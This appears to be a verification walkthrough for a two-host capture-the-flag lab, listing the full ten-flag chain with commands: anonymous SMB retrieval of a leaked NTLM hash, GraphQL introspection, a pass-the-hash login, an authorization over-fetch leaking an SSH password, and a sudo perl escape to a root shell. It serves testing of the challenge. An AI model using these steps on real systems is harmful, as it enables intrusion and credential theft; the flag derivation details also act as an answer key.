# domainzero-master-twosites — live-platform walkthrough

Verified for real on 2026-12-17/18: built both images (`frontdesk` and
`backoffice`), provisioned a real per-team instance of this two-host
box through a live `ctf-orchestrator`, and walked the complete
10-flag chain for real -- including a genuine pass-the-hash GraphQL
login (the raw NTLM hash, never cracked to plaintext) and the real
`perl` GTFOBins privesc to root. Every step below talks only to
`frontdesk`'s published host ports (2222/4000, relayed by its own
`tcp_relay.py` to `backoffice`), exactly as an external player would
-- `backoffice` itself publishes nothing. All 10 flags matched the
platform's own HMAC derivation exactly. No bugs found in the box;
`tests/test_phase18_domainzero_master_twosites.py` (docker backend)
passes cleanly, all 7 tests. (One run hit a transient "provisioning
failed" 500 on `test_cross_team_flag_isolation` under rapid repeated
create/destroy -- same pattern seen on other boxes in this sweep;
retried in isolation and passed cleanly, so not a real bug in this
box.)

## Verified chain

```
# Flags 1-3: anonymous SMB recon on frontdesk
smbclient //<host>/reception -p <smb_port> -N -c "get welcome.txt -"
smbclient //<host>/ops-archive -p <smb_port> -N -c "get readme.txt -"
# -> hints at a second internal site, "backoffice"
smbclient //<host>/ops-archive -p <smb_port> -N -c "get svc_backoffice_pwdump.bak -"
# -> leaks svc-backoffice's NTLM hash: 8846f7eaee8fb117ad06bdd830b7586c

# Flag 4: GraphQL introspection against backoffice, reached through
# frontdesk's own relay (port 4000 -> backoffice:4000)
curl -s http://<host>:<relay_graphql_port>/graphql -H 'Content-Type: application/json' -d '{
  "query": "query { __schema { queryType { fields { name } } mutationType { fields { name description args { name } } } } }"
}'
# -> reveals the login(username, password) mutation's shape

# Flag 5: PASS-THE-HASH -- call login with the RAW NTLM hash, never cracked
curl -s http://<host>:<relay_graphql_port>/graphql -H 'Content-Type: application/json' -d '{
  "query": "mutation { login(username: \"svc-backoffice\", password: \"8846f7eaee8fb117ad06bdd830b7586c\") { token flag } }"
}'
# -> returns an auth token + Flag 5

# Flag 6: GraphQL over-fetch -- the low-privilege svc-backoffice session
# can still read an admin-only record's internalNotes field
curl -s http://<host>:<relay_graphql_port>/graphql -H 'Content-Type: application/json' \
  -H "Authorization: Bearer <token>" -d '{"query": "query { record(id: 2) { id title internalNotes } }"}'
# -> leaks a SECOND credential: boadmin's real Linux SSH password on backoffice

# Flag 7: SSH foothold on backoffice as boadmin, through frontdesk's
# relay (port 2222 -> backoffice:22)
ssh boadmin@<host> -p <relay_ssh_port>   # password: leaked above
cat user.txt
sudo -l   # -> (ALL) NOPASSWD: /usr/bin/perl

# Flag 8: root-only file via the perl GTFOBins escape
sudo perl -e 'exec "cat", "/var/log/backoffice_audit.log";'

# Flags 9-10: full root access via the same escape
sudo perl -e 'exec "cat", "/root/checkpoint_notes.txt", "/root/root.txt";'
# or: sudo perl -e 'exec "/bin/bash";' for an interactive root shell
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-master-twosites:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these.
